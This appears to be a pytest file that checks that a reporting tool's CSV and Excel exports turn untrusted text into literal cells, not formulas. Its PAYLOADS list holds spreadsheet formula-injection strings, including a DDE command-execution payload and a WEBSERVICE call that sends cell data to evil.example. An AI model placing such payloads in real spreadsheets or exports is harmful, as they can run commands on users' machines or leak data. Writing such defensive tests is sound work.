"""Review R1 / H4: untrusted text is written as literal spreadsheet content, never as a formula."""
from __future__ import annotations

import csv
import io
import json

import pytest

openpyxl = pytest.importorskip("openpyxl")

from oreta.exports import csv_safe, is_formula_like, to_csv  # noqa: E402
from oreta.pipeline import run  # noqa: E402

from .fixtures.synthetic.make_export import write  # noqa: E402

PAYLOADS = [
    '=HYPERLINK("https://evil.example","Open")', "=cmd|' /C calc'!A0", "+1+1", "-2+3", "@SUM(1,1)",
    "\t=1+1", "\r=1+1", "  =1+1", "＝1+1", '=WEBSERVICE("https://evil.example/?"&A1)', "-@SUM(A1)",
]


@pytest.mark.parametrize("payload", PAYLOADS)
def test_csv_cells_are_neutralised(payload):
    assert is_formula_like(payload)
    data = to_csv([{"a": payload, "b": "plain text", "c": 3}], ["a", "b", "c"]).decode("utf-8-sig")
    row = next(csv.DictReader(io.StringIO(data)))
    assert row["a"] == "'" + payload and row["b"] == "plain text" and row["c"] == "3"


def test_safe_values_untouched():
    for v in ("Non-privileged users", "21787", "1.000", "", "A-B", "e-mail"):
        assert csv_safe(v) == v


def _malicious_export(tmp_path):
    root = write(tmp_path / "in")
    rp = root / "zt-export" / "assessment-output.json"
    rep = json.loads(rp.read_text(encoding="utf-8-sig"))
    for t, p in zip([x for x in rep["Tests"] if x["TestStatus"] == "Failed"], PAYLOADS):
        t["TestResult"] = "\r\n" + p + "\r\n"
        t["TestTitle"] = p
    rp.write_text(json.dumps(rep), encoding="utf-8")
    return root


def test_end_to_end_no_formula_in_any_export(tmp_path):
    run(_malicious_export(tmp_path), tmp_path / "out")
    ex = tmp_path / "out" / "report" / "exports"
    wb = openpyxl.load_workbook(ex / "oreta_assessment.xlsx")
    formulas = [(ws.title, c.coordinate, c.value) for ws in wb for row in ws.iter_rows() for c in row if c.data_type == "f"]
    assert not formulas, formulas[:5]
    texts = [c.value for ws in wb for row in ws.iter_rows() for c in row if isinstance(c.value, str)]
    assert any(v.startswith("=HYPERLINK") for v in texts)                  # kept literally, as evidence
    for f in ex.glob("*.csv"):
        for row in csv.reader(io.StringIO(f.read_text(encoding="utf-8-sig"))):
            for cell in row:
                assert not is_formula_like(cell), (f.name, cell)
